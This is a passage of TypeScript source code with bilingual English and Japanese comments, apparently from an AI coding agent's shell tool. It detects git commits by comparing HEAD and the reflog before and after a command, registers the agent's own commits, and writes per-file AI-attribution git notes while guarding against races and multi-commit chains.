   * yet, not a git repo, or git failed). Used to detect whether a
   * `git commit` actually created a new commit, independent of the
   * shell's exit code. Goes through `child_process.execFile` rather
   * than {@link ShellExecutionService} so the lookup is unaffected
   * by test mocks of the shell service and stays well clear of any
   * user-supplied shell wrapper.
   *
   * 日本語
   * 現在の HEAD の SHA を読む。取得できない場合（まだコミットが無い、git リポジトリでない、git が失敗した）は null。
   * シェルの終了コードとは独立に、`git commit` が実際に新しいコミットを作ったかを検出するのに使う。
   * {@link ShellExecutionService} ではなく `child_process.execFile` を使うので、シェルサービスのテスト用モックの
   * 影響を受けず、ユーザーが指定したシェルラッパーとも無関係でいられる。
   */
  private async getGitHead(cwd: string): Promise<string | null> {
    return new Promise((resolve) => {
      const child = childProcess.execFile(
        'git',
        ['rev-parse', 'HEAD'],
        { cwd, timeout: 2000, windowsHide: true },
        (error, stdout) => {
          if (error) {
            resolve(null);
            return;
          }
          const sha = String(stdout).trim();
          resolve(sha.length > 0 ? sha : null);
        },
      );
      // Suppress unhandled-error events from the child stream (e.g. ENOENT
      // when git is missing); the callback still receives the error.
      // 子プロセスのストリームからの未処理 error イベント（例: git が無いときの ENOENT）を抑止する。
      // エラー自体はコールバックが受け取る。
      child.on('error', () => {});
    });
  }

  /**
   * Synchronous pre-spawn HEAD probe. Captured BEFORE the user's shell
   * command spawns so a fast `git commit` (hot-cached, no hooks) cannot
   * move HEAD before our async rev-parse has a chance to read it — a real
   * race seen on slow filesystems / heavy contention where preHead would
   * otherwise resolve to the new SHA, postHead would match, and
   * `attachCommitAttribution` would silently skip writing the attribution
   * note even though the commit succeeded.
   *
   * A non-repository, missing git binary, or failed `--git-dir` probe
   * returns `null`. A verified repository whose HEAD has no commit returns
   * `{ sha: null, unborn: true }` instead: callers that need a SHA still
   * see null, while session-commit registration can require an explicitly
   * empty predecessor rather than conflating the unborn state with a
   * failed probe.
   *
   * Worst case is ~10–50 ms of event-loop block per commit-shaped shell
   * command; acceptable trade for correctness of the post-command HEAD
   * comparison.
   *
   * 日本語
   * 起動前の同期的な HEAD の確認。ユーザーのシェルコマンドが起動する「前」に取得するので、高速な `git commit`
   * （キャッシュが効いていてフックも無い）が、非同期の rev-parse が読む前に HEAD を動かしてしまうことはない —
   * 遅いファイルシステムや高負荷時に実際に起きた競合で、そうなると preHead が新しい SHA に解決され、postHead と一致し、
   * コミットは成功したのに `attachCommitAttribution` が帰属 note の書き込みを黙ってスキップしてしまう。
   *
   * リポジトリでない、git の実行ファイルが無い、または `--git-dir` の確認に失敗した場合は `null` を返す。
   * 検証済みのリポジトリで HEAD にコミットが無い場合は、代わりに `{ sha: null, unborn: true }` を返す: SHA が必要な
   * 呼び出し側には依然として null に見え、一方でセッションコミット登録は、unborn 状態と確認失敗を混同せずに
   * 「明示的に空の先行コミット」を要求できる。
   *
   * 最悪でもコミットらしいシェルコマンド 1 回あたり 10〜50ms のイベントループのブロックで、コマンド後の HEAD 比較の
   * 正しさのためには許容できるトレードオフである。
   */
  private getGitHeadBeforeCommand(cwd: string): GitHeadBeforeCommand | null {
    try {
      const stdout = childProcess.execFileSync(
        'git',
        ['rev-parse', '--verify', 'HEAD'],
        {
          cwd,
          timeout: 2000,
          windowsHide: true,
          stdio: ['ignore', 'pipe', 'ignore'],
        },
      );
      const sha = String(stdout).trim();
      if (sha.length > 0) return { sha, unborn: false };
      return null;
    } catch (error) {
      if (
        !(error instanceof Error) ||
        !('status' in error) ||
        error.status !== 128 ||
        !('signal' in error) ||
        error.signal !== null
      ) {
        return null;
      }
      // A failed HEAD lookup is either an unborn branch or no repository.
      // HEAD の取得失敗（終了コード 128）は、unborn のブランチか、リポジトリでないかのどちらか。
      // 【補足】続く `rev-parse --git-dir` が成功すればリポジトリはある → unborn と判定する。
    }
    try {
      childProcess.execFileSync('git', ['rev-parse', '--git-dir'], {
        cwd,
        timeout: 2000,
        windowsHide: true,
        stdio: ['ignore', 'ignore', 'ignore'],
      });
      return { sha: null, unborn: true };
    } catch {
      return null;
    }
  }

  /**
   * Record HEAD in the session registry (`permissions/destructive-commands.ts`)
   * when a `git commit` put it there.
   *
   * The registry used to exempt a later `git commit --amend` from the AUTO
   * destructive-command block. Since #13570 every amend asks for approval and
   * nothing reads it for that decision, but the attribution it records is still
   * what the Co-authored-by trailer and the git notes are written against, so a
   * wrong registration is still a real defect. The registry stays a published
   * export; removing it and this wiring is a separate change.
   *
   * The criterion is "the newest HEAD reflog entry is a `commit` verb, and
   * HEAD moved". Exit code is too strict (`git commit -m x && npm test` can
   * land the commit and then fail). HEAD movement alone is too loose, and
   * fail-open: in `git pull && git commit -m x` with nothing staged, the pull
   * fast-forwards onto somebody else's commit and the commit then exits
   * non-zero — and because `gitCommitContext` does not treat
   * `pull`/`checkout`/`merge` as cwd-shifting and the call site has no
   * exit-code gate, that chain really does reach here. A movement-only test
   * would register a human's SHA as the agent's own.
   *
   * Where the reflog cannot answer at all (`core.logAllRefUpdates` off, reflog
   * expired, git missing) nothing registers, so that branch costs a missing
   * attribution and never a wrong one.
   *
   * The reflog read does *not* establish that this command's own `git commit`
   * created HEAD, and no local read can: `preHead` is taken before the spawn
   * and the reflog after the whole command, so a commit another process lands
   * in the same repository inside that window is the newest `commit:` entry
   * and registers instead — attributing a foreign commit to the agent and
   * costing it its own attribution, since the foreign entry is the newest one.
   * Binding an entry to this child
   * needs a signal not derivable from reflog shape, and the cheap candidate is
   * unsound: a chain-level `GIT_REFLOG_ACTION` stamp rewrites the action of
   * every reflog-writing git call in the single `/bin/bash -c` child, so a
   * trailing `checkout` would write a `commit:` verb too. Per-invocation
   * stamping means changing how the executor spawns. Tracked in #12523.
   *
   * No multi-commit guard, unlike {@link attachCommitAttribution}, which has
   * to *partition* per-file contribution and so bails. In `commit a &&
   * commit b` HEAD is `b`, created by this command, so registering it is
   * sound and `a` stays unregistered.
   *
   * `requirePredecessor` is the promoted path's lineage guard and is
   * deliberately not applied to the foreground one. There, the window
   * between the pre-spawn capture and this reflog read is the command's
   * own duration — the trade-off #12523 tracks and this docblock
   * discloses. On a Ctrl+B promote the same window is the backgrounded
   * child's whole (deliberately long) lifetime, so a commit anybody else
   * lands in this repository meanwhile is not a narrow race but the
   * expected shape, and difference-from-`preHead` alone would adopt it.
   * Passing the captured `preHead` here requires the entry that created
   * HEAD to have moved it *from* that SHA. For an unborn repository the
   * expected predecessor is explicitly `null`, which lets the initial
   * commit register without treating a failed probe as a valid empty
   * history. That sentinel is not provenance: every root commit satisfies
   * it, so a root commit somebody else lands during the promoted window is
   * indistinguishable from this command's own and registers too (#12523).
   * A born HEAD narrows that window but does not close it: a foreign commit
   * landed directly on `preHead` while this command's own commit never
   * landed has the same predecessor and registers too, the same #12523
   * residue. Fail-closed once this command's own commit landed first: a
   * foreign commit on top of it never earns an exemption, and a multi-commit
   * promoted chain (`commit a && commit b`, whose newest entry descends
   * from `a`) loses one it had earned rather than guessing. The foreground
   * call site passes nothing and keeps the disclosed window unchanged.
   *
   * 日本語
   * `git commit` が HEAD を置いた場合に、その HEAD をセッションのレジストリ（`permissions/destructive-commands.ts`）に
   * 記録する。
   *
   * このレジストリは以前、後続の `git commit --amend` を AUTO モードの破壊的コマンドブロックから免除するのに使われて
   * いた。#13570 以降はすべての amend が承認を求めるので、その判断にこれを読む箇所は無いが、ここで記録する帰属情報は
   * 依然として Co-authored-by トレーラーや git notes の書き込み対象の基準なので、誤った登録は今も実際の欠陥になる。
   * レジストリは公開された export のまま残っており、それとこの配線の削除は別の変更として扱う。
   * 【注意: 実装との差異】本ファイル内の他のコメント（「amend 免除」など）は、#13570 以前の挙動を前提に書かれている箇所がある。
   *
   * 判定基準は「HEAD の reflog の最新エントリが `commit` 動詞で、かつ HEAD が動いた」こと。終了コードは厳しすぎる
   * （`git commit -m x && npm test` はコミットを作ってから失敗しうる）。HEAD の移動だけでは緩すぎ、しかも安全側に
   * 倒れない: 何もステージしていない `git pull && git commit -m x` では、pull が他人のコミットへ fast-forward し、
   * その後 commit が 0 以外で終了する — そして `gitCommitContext` は `pull`/`checkout`/`merge` を cwd 移動とみなさず、
   * 呼び出し箇所に終了コードのゲートも無いので、そのチェーンは実際にここまで到達する。移動だけの判定だと、人間の SHA を
   * エージェント自身のものとして登録してしまう。
   *
   * reflog がまったく答えられない場合（`core.logAllRefUpdates` 無効、reflog の期限切れ、git が無い）は何も登録しない
   * ので、その分岐で失うのは帰属情報の欠落だけで、誤った帰属にはならない。
   *
   * reflog の読み取りは、このコマンド自身の `git commit` が HEAD を作ったことを証明「しない」し、ローカルの読み取りで
   * それを証明することはできない: `preHead` は起動前、reflog はコマンド全体の後に取るので、その区間に別プロセスが
   * 同じリポジトリに作ったコミットが最新の `commit:` エントリになり、代わりに登録される — 外部のコミットを
   * エージェントに帰属させ、最新エントリが外部のものなのでエージェント自身の帰属を失う。エントリをこの子プロセスに
   * 結び付けるには reflog の形から導けないシグナルが必要で、安価な候補は不健全である: チェーン単位の
   * `GIT_REFLOG_ACTION` の刻印は、単一の `/bin/bash -c` 子プロセス内で reflog を書くすべての git 呼び出しの動作名を
   * 書き換えるので、末尾の `checkout` も `commit:` 動詞を書いてしまう。呼び出しごとの刻印には実行器の起動方法の
   * 変更が必要。#12523 で追跡中。
   *
   * {@link attachCommitAttribution} と違い、複数コミットのガードは無い。あちらはファイル単位の寄与を「分割」する
   * 必要があるので打ち切るが、`commit a && commit b` では HEAD はこのコマンドが作った `b` なので、それを登録するのは
   * 健全で、`a` は未登録のまま残る。
   *
   * `requirePredecessor` は昇格経路の系譜ガードで、意図的にフォアグラウンド経路には適用しない。フォアグラウンドでは、
   * 起動前の取得とこの reflog 読み取りの間の区間はコマンド自身の実行時間であり、#12523 が追跡しこのドキュメントが
   * 開示しているトレードオフである。Ctrl+B による昇格では同じ区間がバックグラウンド化した子プロセスの（意図的に長い）
   * 生存期間全体になるので、その間に誰かがこのリポジトリに作るコミットは狭い競合ではなく想定される形であり、
   * `preHead` との差分だけではそれを採用してしまう。取得した `preHead` をここに渡すと、HEAD を作ったエントリが HEAD を
   * その SHA「から」動かしたことを要求する。unborn のリポジトリでは期待する先行コミットは明示的に `null` で、失敗した
   * 確認を有効な空の履歴として扱わずに最初のコミットを登録できる。この番兵値は出自の証明ではない: すべてのルート
   * コミットがそれを満たすので、昇格区間中に他人が作ったルートコミットはこのコマンド自身のものと区別できず、やはり
   * 登録される（#12523）。HEAD がある場合は区間は狭まるが閉じはしない: このコマンド自身のコミットが作られないまま
   * `preHead` の直上に外部のコミットが作られると、同じ先行コミットを持つので登録される（同じく #12523 の残課題）。
   * このコマンド自身のコミットが先に作られていれば安全側に倒れる: その上の外部コミットが免除を得ることは無く、
   * 複数コミットの昇格チェーン（`commit a && commit b`。最新エントリは `a` の子孫）は推測せずに、得ていたはずの免除を
   * 失う。フォアグラウンドの呼び出し箇所は何も渡さず、開示済みの区間をそのまま保つ。
   */
  private async trackSessionCommit(
    cwd: string,
    preHead: string | null,
    requirePredecessor?: string | null,
  ): Promise<void> {
    const head = await this.getGitHeadOrigin(cwd);
    if (
      head !== null &&
      requirePredecessor !== undefined &&
      head.predecessor !== requirePredecessor
    ) {
      // Same visibility contract as the `head === null` branch below: say
      // which side of the lineage check failed.
      // 下の `head === null` 分岐と同じ可視性の約束: 系譜チェックのどちら側が失敗したかを示す。
      const predecessorLabel =
        requirePredecessor === null
          ? '(unborn)'
          : requirePredecessor.slice(0, 12);
      debugLogger.warn(
        `Session commit not registered in ${cwd}: the newest HEAD reflog entry descends from ` +
          `${head.predecessor ?? '(no predecessor)'}, not from the pre-spawn HEAD ` +
          `${predecessorLabel}, so it was not created by this command.`,
      );
      return;
    }
    // Neither condition subsumes the other: `createdByCommit` rejects a HEAD
    // something else relocated, and the `preHead` comparison rejects a commit
    // that never moved HEAD (nothing staged), which would otherwise
    // re-register the pre-existing HEAD.
    // どちらの条件も他方を包含しない: `createdByCommit` は他の何かが付け替えた HEAD を弾き、`preHead` との比較は
    // HEAD を動かさなかったコミット（何もステージしていない）を弾く。後者が無いと既存の HEAD を再登録してしまう。
    if (head !== null && head.createdByCommit && head.sha !== preHead) {
      registerSessionCommit(head.sha);
    } else if (head === null) {
      // Failing closed is the intent; failing closed *invisibly* is not.
      // Nothing else separates "the reflog could not answer" (reflogs off,
      // expired, probe timed out) from a genuine attribution failure. Same
      // shape as the attribution refusal in `attachCommitAttribution`.
      // 安全側に倒れるのは意図どおりだが、「見えない形で」倒れるのは意図ではない。「reflog が答えられなかった」
      // （reflog 無効、期限切れ、確認のタイムアウト）と本当の帰属失敗を区別するものは他に無い。
      // `attachCommitAttribution` の帰属拒否と同じ形。
      debugLogger.warn(
        `Session commit not registered in ${cwd}: the HEAD reflog could not answer, so this commit is not attributed to the session.`,
      );
    }
  }

  /**
   * Read HEAD, the reflog action that last moved it, and the SHA that
   * entry moved it *from*, in one subprocess.
   *
   * `--no-show-signature` is required, not cosmetic: with
   * `log.showSignature=true` git prints the signature verdict ahead of the
   * formatted output, shifting both fields and making an agent's own signed
   * commit look uncommitted. Inert when nothing is signed.
   *
   * `-2` rather than `-1` so the second entry's SHA is available as the
   * newest entry's predecessor — the lineage input
   * {@link trackSessionCommit} requires on the promoted path. It costs one
   * extra reflog record inside the same 2 s budget.
   *
   * Returns `null` when git cannot answer (not a repo, no HEAD, reflog off or
   * expired, git missing) so every caller fails closed. `predecessor` is
   * `null` when the reflog holds a single entry (an initial commit, or one
   * expired down to a single record).
   *
   * 日本語
   * HEAD、それを最後に動かした reflog の動作名、そしてそのエントリが HEAD を「どこから」動かしたかの SHA を、
   * 1 回のサブプロセスで読む。
   *
   * `--no-show-signature` は見た目のためではなく必須: `log.showSignature=true` だと git は整形済み出力の前に署名の
   * 検証結果を出力し、両フィールドがずれて、エージェント自身の署名付きコミットがコミットされていないように見えてしまう。
   * 何も署名されていなければ影響は無い。
   *
   * `-1` ではなく `-2` にして、2 番目のエントリの SHA を最新エントリの先行コミットとして得られるようにする — これは
   * 昇格経路で {@link trackSessionCommit} が必要とする系譜の入力。同じ 2 秒の予算内で reflog レコードが 1 つ増えるだけ。
   *
   * git が答えられない場合（リポジトリでない、HEAD が無い、reflog 無効/期限切れ、git が無い）は `null` を返し、
   * すべての呼び出し側が安全側に倒れるようにする。reflog にエントリが 1 つしか無い場合（最初のコミット、または期限切れで
   * 1 レコードまで減った場合）、`predecessor` は `null`。
   */
  private async getGitHeadOrigin(cwd: string): Promise<{
    sha: string;
    createdByCommit: boolean;
    predecessor: string | null;
  } | null> {
    return new Promise((resolve) => {
      const child = childProcess.execFile(
        'git',
        ['log', '-g', '-2', '--no-show-signature', '--format=%H%n%gs', 'HEAD'],
        { cwd, timeout: 2000, windowsHide: true },
        (error, stdout) => {
          if (error) {
            resolve(null);
            return;
          }
          // One line per field, newest entry first: its SHA, its reflog
          // subject, then the previous entry's SHA (whose subject is not
          // read).
          // 1 行 1 フィールド、最新エントリが先: その SHA、その reflog の件名、次に 1 つ前のエントリの SHA
          // （その件名は読まない）。
          // 【補足】`const [a, b, c] = 配列` は配列の分割代入。
          const [sha, subject, predecessor] = String(stdout).split('\n');
          if (!sha || !subject) {
            resolve(null);
            return;
          }
          // Reflog verbs are not localised by git. `\b` admits `commit:`,
          // `commit (initial|amend|merge):` and excludes every other verb.
          // reflog の動詞は git によってローカライズされない。`\b` により `commit:` と
          // `commit (initial|amend|merge):` を受け入れ、それ以外の動詞はすべて除外する。
          resolve({
            sha: sha.trim(),
            createdByCommit: /^commit\b/.test(subject),
            predecessor: predecessor?.trim() || null,
          });
        },
      );
      // Suppress unhandled-error events from the child stream (e.g. ENOENT
      // when git is missing); the callback still receives the error.
      // 子プロセスのストリームからの未処理 error イベント（例: git が無いときの ENOENT）を抑止する。
      // エラー自体はコールバックが受け取る。
      child.on('error', () => {});
    });
  }

  /**
   * After a successful git commit, attach per-file AI attribution metadata
   * as git notes. Analyzes staged files via `git diff` to calculate real
   * AI vs human contribution percentages.
   *
   * Detects commit creation by HEAD movement, not by shell exit code:
   * for compound commands like `git commit -m "x" && npm test`, the
   * commit can succeed and a later step can fail. Gating on `exitCode
   * !== 0` would skip attribution for the successful commit, so we
   * compare pre- and post-command HEAD instead.
   *
   * Respects the gitCoAuthor.commit setting: if the user disables commit
   * attribution, the per-file note is skipped too (same toggle governs
   * the Co-authored-by trailer and the git-notes payload).
   *
   * 日本語
   * git commit の成功後、ファイル単位の AI 帰属メタデータを git notes として付ける。`git diff` でステージされた
   * ファイルを解析し、AI と人間の実際の寄与率を計算する。
   *
   * コミットの作成はシェルの終了コードではなく HEAD の移動で検出する: `git commit -m "x" && npm test` のような複合
   * コマンドでは、コミットが成功した後のステップが失敗しうる。`exitCode !== 0` でゲートすると成功したコミットの帰属を
   * スキップしてしまうので、代わりにコマンド前後の HEAD を比較する。
   *
   * gitCoAuthor.commit 設定を尊重する: ユーザーがコミットの帰属付与を無効にしたら、ファイル単位の note もスキップする
   * （同じ設定が Co-authored-by トレーラーと git notes のペイロードの両方を制御する）。
   * 【補足】戻り値はユーザーに見せる 1 行警告（null なら警告不要）。CommitAttributionService（シングルトン）が
   * セッション中の AI の編集量を蓄積しており、コミット時にそれを note に書き出してクリアする。
   */
  private async attachCommitAttribution(
    cwd: string,
    preHead: string | null,
    isAmend: boolean,
  ): Promise<string | null> {
    // Returns a one-line warning suitable for appending to the tool's
    // returnDisplay when a write that the user could plausibly fix
    // (note exec failure, payload too large, exception during diff
    // analysis) drops the AI-attribution note. Returns null when the
    // skip is intentional / inherent to the situation (no commit
    // landed, multi-commit chain, attribution toggle off, no tracked
    // edits) — those don't need user-visible feedback.
    // Caller (`execute`) gates this with `commitCtx.attributableInCwd`,
    // so we don't re-parse the command here. Re-parsing would be dead
    // work and a maintenance trap — if the two checks ever drifted,
    // trailer injection and git-notes writes could diverge silently.
    //
    // 日本語
    // ユーザーが対処できそうな書き込み（note の exec 失敗、ペイロード過大、差分解析中の例外）で AI 帰属 note が
    // 落ちた場合は、ツールの returnDisplay に追記するのに適した 1 行警告を返す。スキップが意図的・状況上避けられない
    // 場合（コミットが作られなかった、複数コミットのチェーン、帰属付与の設定が無効、追跡中の編集が無い）は null を返す —
    // それらはユーザーに見えるフィードバックを必要としない。
    // 呼び出し側（`execute`）が `commitCtx.attributableInCwd` でゲートしているので、ここではコマンドを再解析しない。
    // 再解析は無駄な処理であり保守上の罠でもある — 2 つの判定がずれると、トレーラーの注入と git notes の書き込みが
    // 黙って食い違いうる。

    const postHead = await this.getGitHead(cwd);
    const commitCreated = postHead !== null && postHead !== preHead;
    const attributionService = CommitAttributionService.getInstance();

    if (!commitCreated) {
      // HEAD didn't move in this cwd. Possible causes:
      //   1. Commit failed (hook rejected, nothing staged, etc.)
      //   2. User did `git commit && git reset HEAD~1` — HEAD reverted
      //   3. Submodule case (`cd submodule && git commit`) — the inner
      //      repo's HEAD moved, ours didn't
      // We can't tell these apart reliably from here. Dropping the
      // per-file attributions on (1)/(2) is fine in isolation, but on
      // (3) we'd silently lose the user's outer-repo edits even though
      // none of them were committed. Leave attributions intact instead:
      // a later successful commit will overwrite the counters and the
      // accumulated aiContribution still represents real AI work.
      //
      // 日本語
      // この cwd では HEAD が動かなかった。考えられる原因:
      //   1. コミットが失敗した（フックによる拒否、何もステージしていない等）
      //   2. ユーザーが `git commit && git reset HEAD~1` をした — HEAD が元に戻った
      //   3. サブモジュールのケース（`cd submodule && git commit`）— 内側のリポジトリの HEAD は動いたが、こちらは動いていない
      // ここからはこれらを確実に区別できない。(1)/(2) でファイル単位の帰属を捨てるのは単独なら問題ないが、(3) では
      // 外側リポジトリでのユーザーの編集は一つもコミットされていないのに、それらを黙って失うことになる。代わりに帰属情報は
      // そのまま残す: 後の成功したコミットがカウンタを上書きし、蓄積された aiContribution は依然として実際の AI の作業を表す。
      return null;
    }

    // Refuse to attribute when a single shell command produced more
    // than one commit (e.g. `git commit -m a && git commit -m b`).
    // Our singleton has no way to partition the per-file AI
    // contribution across the individual commits, so attaching the
    // combined note to HEAD would mis-attribute earlier commits'
    // changes to the last one. Snapshot prompt counters and bail.
    //
    // For a brand-new repo (preHead === null), use `git rev-list
    // --count HEAD` so the very first compound `init && commit a &&
    // commit b` chain still gets caught.
    //
    // 日本語
    // 1 つのシェルコマンドが複数のコミットを作った場合（例: `git commit -m a && git commit -m b`）は帰属付与を拒否する。
    // シングルトンにはファイル単位の AI 寄与を個々のコミットに分割する手段が無いので、まとめた note を HEAD に付けると、
    // 前のコミットの変更を最後のコミットに誤って帰属させてしまう。プロンプトのカウンタをスナップショットして打ち切る。
    //
    // 新規リポジトリ（preHead === null）では `git rev-list --count HEAD` を使い、最初の複合コマンド
    // `init && commit a && commit b` も検出できるようにする。
    const commitCount =
      preHead !== null
        ? await this.countCommitsAfter(cwd, preHead, postHead)
        : await this.countCommitsFromRoot(cwd, postHead);
    // commitCreated has already established that HEAD moved, so we
    // expect exactly 1 commit. Anything else is suspicious:
    // - >1: actual multi-commit chain we can't partition
    // - 0:  rev-list errored / timed out — could not verify, so
    //   we'd otherwise silently attribute as a single commit even
    //   though the count is unknown
    // Bail in either case.
    // commitCreated で HEAD が動いたことは確定しているので、ちょうど 1 コミットのはず。それ以外は疑わしい:
    // - 1 より大きい: 分割できない本当の複数コミットのチェーン
    // - 0: rev-list がエラー/タイムアウトした — 検証できなかったので、何もしなければ数が不明なのに単一コミットとして
    //   黙って帰属付与してしまう
    // どちらの場合も打ち切る。
    if (commitCount !== 1) {
      const reason =
        commitCount === 0
          ? 'commit count unavailable (rev-list failed) ' +
            'after HEAD moved — refusing to assume single commit'
          : `multi-commit shell command (${commitCount} commits since ` +
            `${preHead ? preHead.slice(0, 12) : 'repo root'})`;
      debugLogger.warn(`Refusing AI attribution: ${reason}.`);
      // Snapshot the prompt counter but do NOT clear per-file
      // attributions: in a `commit a && commit b` chain, the user
      // may have unstaged AI edits to files that appeared in NEITHER
      // commit. Wholesale-clearing here would erase those even
      // though the rest of the flow is built to preserve unstaged
      // entries across partial commits.
      // プロンプトのカウンタはスナップショットするが、ファイル単位の帰属はクリア「しない」: `commit a && commit b` の
      // チェーンでは、ユーザーがどちらのコミットにも含まれないファイルへの未ステージの AI 編集を持っているかもしれない。
      // ここで丸ごと消すと、部分コミットをまたいで未ステージのエントリを保持するよう作られた残りの流れに反して、
      // それらを消してしまう。
      attributionService.noteCommitWithoutClearing();
      return null;
    }

    // 【補足】次のコメントの訳: 新しいコミットが作られた。ファイル単位の帰属が何も追跡されていなくても（まれだが
    // ありうる — 例: ユーザーが外部の変更をコミットした）、プロンプトのカウンタを「最後のコミット時点」として
    // スナップショットする必要がある。そうしないと、後の `gh pr create` が複数コミットにまたがる水増しされた
    // N-shot 数を報告してしまう。
    // A new commit landed. Even when no per-file attribution was
    // tracked (rare but possible — e.g. user committed external
    // changes), we still need to snapshot the prompt counters as
    // "at last commit" so a later `gh pr create` doesn't report an
    // inflated N-shotted count spanning multiple commits.
    if (!attributionService.hasAttributions()) {
      attributionService.noteCommitWithoutClearing();
      return null;
    }

    let committedAbsolutePaths: Set<string> | null = null;
    // Separate from `committedAbsolutePaths` so a failed note write
    // (oversized payload, `git notes` non-zero exit, exception) does
    // NOT also delete the per-file attribution data the user might
    // need to amend & retry. `shouldClear` flips to the partial-clear
    // set only on (a) note-write success, or (b) attribution toggle
    // OFF — both cases where the file is genuinely "done" from the
    // attribution path's POV.
    // `committedAbsolutePaths` とは別にしておくことで、note の書き込み失敗（ペイロード過大、`git notes` の 0 以外の終了、
    // 例外）が、ユーザーが amend して再試行するのに必要かもしれないファイル単位の帰属データまで消すことはない。
    // `shouldClear` が部分クリア用の集合になるのは (a) note の書き込み成功、または (b) 帰属付与の設定が OFF の場合だけ
    // — どちらも帰属処理の観点からそのファイルが本当に「完了」した場合である。
    let shouldClear: Set<string> | null = null;
    let warning: string | null = null;
    try {
      // Analyze the just-committed files by diffing the captured
      // `postHead` against its parent (or `preHead` for amend). All
      // diff calls are SHA-pinned so a post-commit hook / chained
      // `git tag` / parallel git process moving HEAD between the
      // analysis phase and the note write can't leave the note
      // attached to commit A but describing commit B.
      // 取得した `postHead` をその親（amend なら `preHead`）と比較して、コミットされたばかりのファイルを解析する。
      // 差分取得の呼び出しはすべて SHA で固定しているので、解析段階と note 書き込みの間に post-commit フック / 連鎖した
      // `git tag` / 並行する git プロセスが HEAD を動かしても、コミット A に付いた note がコミット B を説明する、
      // という事態にはならない。
      const stagedInfo = await this.getCommittedFileInfo(
        cwd,
        isAmend,
        postHead,
        preHead,
      );

      // null = analysis failed (shallow clone, --amend without reflog,
      // partial diff failure, etc.). Leave `committedAbsolutePaths`
      // null so the finally block calls `noteCommitWithoutClearing()`
      // — snapshotting the prompt counter while leaving per-file
      // attributions intact. (Earlier revisions of this code did a
      // wholesale clear here, but that erased pending unstaged AI
      // edits for files outside the just-failed commit; the
      // smaller-evil trade-off is documented in the finally block.)
      // Skip the note write entirely — emitting a structurally valid
      // but factually wrong all-zero note is worse than no note.
      //
      // 日本語
      // null = 解析に失敗した（shallow clone、reflog の無い --amend、差分取得の一部失敗など）。`committedAbsolutePaths` を
      // null のままにして、finally ブロックが `noteCommitWithoutClearing()` を呼ぶようにする — プロンプトのカウンタは
      // スナップショットし、ファイル単位の帰属はそのまま残す。（このコードの以前の版はここで丸ごとクリアしていたが、
      // 失敗したばかりのコミット外のファイルに対する保留中の未ステージ AI 編集まで消していた。より小さな害を選ぶ
      // トレードオフは finally ブロックに記載している。）
      // note の書き込みは完全にスキップする — 構造的には正しいが事実として誤った全ゼロの note を出すのは、note が無い
      // より悪い。
      if (stagedInfo === null) {
        warning =
          'AI attribution note skipped: could not analyze the commit ' +
          'diff (shallow clone, missing reflog for --amend, or partial ' +
          '`git diff` failure). Co-authored-by trailer is unaffected.';
        return warning; // finally still runs for cleanup （後片付けのため finally は引き続き実行される）
      }

      // Pass the actual model name (e.g. `qwen3-coder-plus`) rather than the
      // co-author display label so the note's `generator` field reflects
      // which model produced the changes — and so generateNotePayload's
      // sanitizeModelName() actually has the codename it's meant to scrub.
      // The base directory must be the git repo root: getCommittedFileInfo
      // returns paths relative to `git rev-parse --show-toplevel`, and any
      // mismatch here would cause path.relative to produce `../...` keys
      // that never match in the AI-attribution lookup.
      //
      // 日本語
      // co-author の表示ラベルではなく実際のモデル名（例: `qwen3-coder-plus`）を渡し、note の `generator` フィールドが
      // どのモデルが変更を作ったかを反映するようにする — また generateNotePayload の sanitizeModelName() が、消すべき
      // コードネームを実際に受け取れるようにする。
      // 基準ディレクトリは git リポジトリのルートでなければならない: getCommittedFileInfo は
      // `git rev-parse --show-toplevel` からの相対パスを返すので、ここで食い違うと path.relative が `../...` のキーを
      // 生成し、AI 帰属の検索で決して一致しなくなる。
      // 【注意: 実装との差異】このコメントの前半（モデル名を渡す話）は直下の baseDir の行ではなく、少し下の
      // generateNotePayload(..., this.config.getModel()) の呼び出しに対応する。
      const baseDir = stagedInfo.repoRoot ?? this.config.getTargetDir();

      // 【補足】次のコメントの訳: このコミットに実際に含まれた絶対パスを取得し、finally ブロックで部分クリアできる
      // ようにする。AI が編集したがユーザーが `git add` しなかったファイルは、後のコミットのために追跡し続けるべきである。
      //
      // 差分の各パスをその場で解決し直すのではなく、`fileAttributions` にすでに保存されている正規化済みキー
      // （recordEdit が realpathSync ですべての要素を正規化する）と照合する。解決し直す方式は、削除されたファイル
      // （realpathSync は末端が無いと例外を投げる）や、途中にシンボリックリンクのディレクトリがあるファイル
      // （path.resolve は基準部分しか正規化しない）で失敗し、どちらも保存済みの正規化キーと一致しない後片付け用キーを
      // 生成して、古いファイル単位の帰属が後続のコミットに漏れていた。
      // Capture the absolute paths actually included in this commit so
      // the finally block can do a partial clear: files the AI edited
      // but the user didn't `git add` should still be tracked for a
      // later commit.
      //
      // Match against the canonical keys already stored in
      // `fileAttributions` (recordEdit canonicalises every component
      // via realpathSync) rather than re-resolving each diff path on
      // the fly. Re-resolving fails for deleted files (realpathSync
      // throws on a missing leaf) and for files behind intermediate
      // symlinked directories (path.resolve only canonicalises the
      // base) — both cases produced cleanup keys that didn't match
      // the stored canonical keys, leaking stale per-file attribution
      // into subsequent commits.
      let canonicalBase: string;
      try {
        canonicalBase = fs.realpathSync(baseDir);
      } catch {
        canonicalBase = baseDir;
      }

      attributionService.applyCommittedRenames(
        stagedInfo.renamedFiles,
        canonicalBase,
      );

      // First-pass match: which tracked entries are part of THIS
      // commit? Validation must run against this subset only — a
      // tracked file the user didn't stage isn't in HEAD's new tree
      // post-commit (HEAD still has the pre-AI-edit version), so
      // `git show HEAD:<rel>` would return the OLD content and the
      // hash divergence check would drop the AI's pending unstaged
      // work. Scope the reader to the committed set only.
      // 第 1 段階の照合: 追跡中のエントリのうち、どれが「この」コミットに含まれるか。検証はこの部分集合に対してだけ
      // 行わなければならない — ユーザーがステージしなかった追跡中のファイルはコミット後の HEAD の新しいツリーに無い
      // （HEAD には AI 編集前の版がまだある）ので、`git show HEAD:<rel>` は「古い」内容を返し、ハッシュの不一致チェックが
      // AI の保留中の未ステージ作業を落としてしまう。読み取り対象をコミットされた集合だけに絞る。
      const committedScope = attributionService.matchCommittedFiles(
        stagedInfo.files,
        canonicalBase,
      );

      // Drop tracked entries whose COMMITTED content has diverged
      // from what AI's last write recorded — catches the case where
      // the user paste-replaced via an external editor, ran
      // `git checkout`, or otherwise modified the file outside the
      // Edit/Write tools. Validate against the COMMITTED blob rather
      // than the live working tree: the user can `git add` AI's
      // content, then make additional unstaged edits, then
      // `git commit` — the commit's blob still matches AI's recorded
      // hash, but the working-tree file does not. A working-tree
      // comparison would drop the entry on a commit that legitimately
      // came from AI.
      //
